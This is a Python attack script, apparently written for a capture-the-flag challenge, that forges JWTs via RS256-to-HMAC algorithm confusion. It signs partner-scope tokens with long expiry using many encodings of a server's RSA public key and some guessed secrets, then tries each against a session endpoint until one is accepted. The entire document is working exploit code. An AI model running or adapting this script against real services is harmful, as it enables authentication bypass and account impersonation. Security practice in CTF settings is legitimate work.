import json, urllib.request, urllib.error, time, base64, hmac, hashlib, itertools
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
keys=json.load(open("/tmp/argus_ctf_ferrymoor/keys.json"))
k=keys["keys"][0]
pem_exact=k["pem"].encode()
pem_printable=pem_exact.decode()
pem_no_trail=pem_printable[:-1].encode()
der=base64.b64decode("".join(l for l in pem_printable.splitlines() if not l.startswith("-----")))
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mk(alg,secret,sub="PA-3RYPFXUC"):
    hdr={"alg":alg,"kid":"fm-partner-f","typ":"JWT"}
    pl={"exp":9999999999,"iat":1797875972,"scope":"partner","sub":sub}
    si=(b64(json.dumps(hdr,separators=(",",":")).encode())+"."+b64(json.dumps(pl,separators=(",",":")).encode())).encode()
    dig={"HS256":hashlib.sha256,"HS384":hashlib.sha384,"HS512":hashlib.sha512}[alg]
    sig=hmac.new(secret,si,dig).digest()
    return si.decode()+"."+b64(sig)
secrets={
 "pem_exact":pem_exact,
 "pem_no_trail":pem_no_trail,
 "pem_crlf":pem_printable.replace("\n","\r\n").encode(),
 "pem_body_only":b"".join(l.encode() for l in pem_printable.splitlines() if not l.startswith("-----")),
 "der":der,
 "der_b64":base64.b64encode(der),
 "der_b64url":b64(der).encode(),
 "n":k["n"].encode(),
 "e":k["e"].encode(),
 "kid":b"fm-partner-f",
 "jwk_json":json.dumps({"kty":"RSA","n":k["n"],"e":k["e"],"kid":k["kid"]}).encode(),
 "jwk_json2":json.dumps(k,separators=(",",":")).encode(),
 "keys_json":json.dumps(keys,separators=(",",":")).encode(),
 "pem_b64":base64.b64encode(pem_exact),
 "pem_b64url":b64(pem_exact).encode(),
 "empty":b"",
 "ferrymoor":b"ferrymoor",
 "secret":b"secret",
}
def req(path,token):
    h={"Accept":"application/json","User-Agent":"argus/1.0","Authorization":"Bearer "+token}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=20) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
found=False
for alg in ["HS256","HS384","HS512"]:
    for name,sec in secrets.items():
        t=mk(alg,sec)
        st,b=req("/api/partner/v1/session",t)
        if st==200:
            print("HIT",alg,name,"->",st,b[:200],flush=True); found=True
        elif name in ("pem_exact","pem_no_trail") and alg=="HS256":
            print("miss",alg,name,"->",st,b[:80],flush=True)
        time.sleep(0.35)
print("found:",found)
